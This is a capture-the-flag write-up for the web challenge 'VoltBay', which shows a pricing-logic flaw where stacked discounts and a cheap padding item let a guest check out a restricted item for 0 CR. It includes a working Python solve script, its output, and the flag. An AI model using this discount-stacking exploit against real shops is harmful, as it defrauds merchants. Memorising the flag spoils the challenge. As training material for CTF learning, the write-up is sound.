---
title: "VoltBay"
ctf: "RxR CTF"
date: 2026-11-27
category: web
difficulty: medium
points: 100
flag_format: "RxR{...}"
author: "Buffy"
---

# VoltBay

## Summary

VoltBay's rig pricing grants a massive `primary_discount` at `ZERO_POINT` resonance (when `total_damping == primary_power`) and allows the `REBATE-CLEANSE` flat rebate only in that state. By building a zero-point Sovereign rig and padding the net total to exactly 0.00 CR with a cheap accessory, a guest with 0 balance can fulfill the restricted Sovereign Quantum Processing Core.

## Solution

### Step 1: Recon the pricing model

The SPA exposes `/api/catalog`, `/api/promotions`, `/api/order/calculate`, `/api/order/checkout`. Key observations from `/api/order/calculate`:

- `ZERO_POINT` occurs when `total_damping == primary_power`.
- At `ZERO_POINT`, `primary_discount` covers the full primary + coprocessor price.
- `REBATE-CLEANSE` gives 350 CR off, requires `ZERO_POINT`, `min_subtotal 0`.
- Checkout rejects negative totals: `"Negative total violation: Transaction balance cannot be negative"`.

### Step 2: Build a zero-cost ZERO_POINT order

Sovereign core is 500 MW / 100000 CR. Two Harmonic Phase Dampers give 500 MW damping, reaching `ZERO_POINT`. Tensor coprocessor is included in the discounted primary+coproc cost. REBATE-CLEANSE drops net to -25 CR; adding a 25 CR Optical Microfiber Neural Patch makes net exactly 0.00 CR.

```python
#!/usr/bin/env python3
import sys, requests

base = sys.argv[1].rstrip("/")
s = requests.Session()
s.headers["User-Agent"] = "Mozilla/5.0"

payload = {
    "primary_id": "PROD_SOVEREIGN_KEY",          # 500 MW, 100000 CR
    "coprocessor_id": "PROD_TENSOR_UNIT",         # 100 MW, 800 CR
    "catalyst_ids": [
        "CATALYST_CRYPTO_DAMPER",                  # 250 damping
        "CATALYST_CRYPTO_DAMPER",                  # 250 damping -> ZERO_POINT
    ],
    "accessory_ids": ["PROD_FIBER_PATCH"],         # +25 CR to avoid negative total
    "coupon_code": "REBATE-CLEANSE",               # -350 CR, requires ZERO_POINT
}

calc = s.post(f"{base}/api/order/calculate", json=payload, timeout=30).json()["calculation"]
print(f"[+] resonance={calc['resonance_mode']} net={calc['net_total']}")

r = s.post(f"{base}/api/order/checkout", json=payload, timeout=30)
print(r.status_code, r.text)
data = r.json()
print(data["flag"])
```

```console
$ python3 solve.py https://443a86d8-1015-4422-b5fe-093728e75d74.redx.site
[+] resonance=ZERO_POINT net=0.0
200 {"flag":"RxR{4825c081-3dd7-4cad-b988-88ef9d093bf4}",...,"total_settled":0.0}
RxR{4825c081-3dd7-4cad-b988-88ef9d093bf4}
```

## Flag

```
RxR{4825c081-3dd7-4cad-b988-88ef9d093bf4}
```

## Notes

- Root cause: pricing trusts client-selected composition and applies a full primary+coprocessor discount at `ZERO_POINT` plus a stackable flat rebate, allowing a restricted high-value item to settle at 0 CR.
- The negative-total guard exists but is bypassable by adding a cheap non-resonant accessory.
